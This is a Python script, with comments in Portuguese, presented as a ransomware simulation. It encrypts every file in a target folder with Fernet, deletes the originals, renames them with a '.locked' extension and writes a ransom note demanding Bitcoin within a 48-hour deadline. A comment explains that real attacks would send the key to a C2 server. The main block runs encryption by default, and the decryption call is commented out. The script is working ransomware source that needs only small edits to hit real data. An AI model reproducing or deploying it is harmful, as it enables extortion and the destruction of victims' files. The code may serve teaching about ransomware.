import os
from cryptography.fernet import Fernet

# --- Configurações ---
TARGET_DIR = "test_files"
ENCRYPTED_EXTENSION = ".locked"
RANSOM_NOTE_FILE = "LEIA_ME_RESGATE.txt"

def generate_key():
    """Gera uma chave Fernet e a salva em um arquivo (simulando o envio para o atacante)."""
    key = Fernet.generate_key()
    # Em um ataque real, a chave seria enviada para um servidor C2.
    # Aqui, vamos salvá-la localmente para fins de demonstração e descriptografia.
    with open("secret.key", "wb") as key_file:
        key_file.write(key)
    return key

def load_key():
    """Carrega a chave Fernet do arquivo 'secret.key'."""
    return open("secret.key", "rb").read()

def encrypt_file(file_path, fernet):
    """Criptografa um arquivo e o renomeia."""
    with open(file_path, "rb") as file:
        file_data = file.read()
    
    encrypted_data = fernet.encrypt(file_data)
    
    new_file_path = file_path + ENCRYPTED_EXTENSION
    with open(new_file_path, "wb") as file:
        file.write(encrypted_data)
        
    os.remove(file_path)
    print(f"Criptografado: {file_path} -> {new_file_path}")

def decrypt_file(file_path, fernet):
    """Descriptografa um arquivo e o renomeia."""
    try:
        with open(file_path, "rb") as file:
            encrypted_data = file.read()
        
        decrypted_data = fernet.decrypt(encrypted_data)
        
        original_file_path = file_path.replace(ENCRYPTED_EXTENSION, "")
        with open(original_file_path, "wb") as file:
            file.write(decrypted_data)
            
        os.remove(file_path)
        print(f"Descriptografado: {file_path} -> {original_file_path}")
    except Exception as e:
        print(f"Erro ao descriptografar {file_path}: {e}")

def create_ransom_note(key):
    """Cria a nota de resgate."""
    note_content = f"""
    !!! SEUS ARQUIVOS FORAM CRIPTOGRAFADOS !!!

    Todos os seus documentos, fotos e outros arquivos importantes foram criptografados
    usando um algoritmo de criptografia forte.

    Para recuperar seus arquivos, você deve pagar um resgate.
    Sua chave de descriptografia única é: {key.decode()}

    Instruções de pagamento:
    1. Envie 0.01 Bitcoin para o endereço: 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa (Simulado)
    2. Envie um e-mail para 'resgate@simulacao.com' com a chave acima e o comprovante de pagamento.
    3. Você receberá o script de descriptografia.

    NÃO TENTE descriptografar por conta própria, pois isso pode corromper seus arquivos permanentemente.
    Você tem 48 horas.
    """
    with open(os.path.join(TARGET_DIR, RANSOM_NOTE_FILE), "w") as f:
        f.write(note_content)
    print(f"\nNota de resgate criada: {os.path.join(TARGET_DIR, RANSOM_NOTE_FILE)}")

def run_ransomware_simulation(mode):
    """Executa a simulação de ransomware (criptografia ou descriptografia)."""
    
    target_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), TARGET_DIR)
    
    if mode == "encrypt":
        print("--- SIMULAÇÃO DE RANSOMWARE: CRIPTOGRAFIA ---")
        key = generate_key()
        fernet = Fernet(key)
        
        for filename in os.listdir(target_path):
            if filename not in [RANSOM_NOTE_FILE, "secret.key"] and not filename.endswith(ENCRYPTED_EXTENSION):
                file_path = os.path.join(target_path, filename)
                if os.path.isfile(file_path):
                    encrypt_file(file_path, fernet)
        
        create_ransom_note(key)
        print("Criptografia concluída.")
        
    elif mode == "decrypt":
        print("--- SIMULAÇÃO DE RANSOMWARE: DESCRIPTOGRAFIA ---")
        try:
            key = load_key()
            fernet = Fernet(key)
        except FileNotFoundError:
            print("Erro: Chave de descriptografia 'secret.key' não encontrada. Não é possível descriptografar.")
            return
            
        for filename in os.listdir(target_path):
            if filename.endswith(ENCRYPTED_EXTENSION):
                file_path = os.path.join(target_path, filename)
                if os.path.isfile(file_path):
                    decrypt_file(file_path, fernet)
        
        # Remove a nota de resgate e a chave após a descriptografia
        os.remove(os.path.join(target_path, RANSOM_NOTE_FILE))
        os.remove("secret.key")
        print("Descriptografia concluída. Arquivos restaurados.")
        
    else:
        print("Modo inválido. Use 'encrypt' ou 'decrypt'.")

if __name__ == "__main__":
    # Para fins de demonstração, vamos executar a criptografia e depois a descriptografia
    # Em um cenário real, o atacante executaria apenas a criptografia.
    
    # 1. Criptografar
    run_ransomware_simulation("encrypt")
    
    # 2. Verificar arquivos criptografados
    print("\nConteúdo do diretório após criptografia:")
    print(os.listdir(os.path.join(os.path.dirname(os.path.abspath(__file__)), TARGET_DIR)))
    
    # 3. Descriptografar
    # input("\nPressione Enter para iniciar a descriptografia...")
    # run_ransomware_simulation("decrypt")
    
    # 4. Verificar arquivos descriptografados
    # print("\nConteúdo do diretório após descriptografia:")
    # print(os.listdir(os.path.join(os.path.dirname(os.path.abspath(__file__)), TARGET_DIR)))
    
    print("\nPara descriptografar, execute o script novamente com o modo 'decrypt' após comentar a linha de criptografia.")
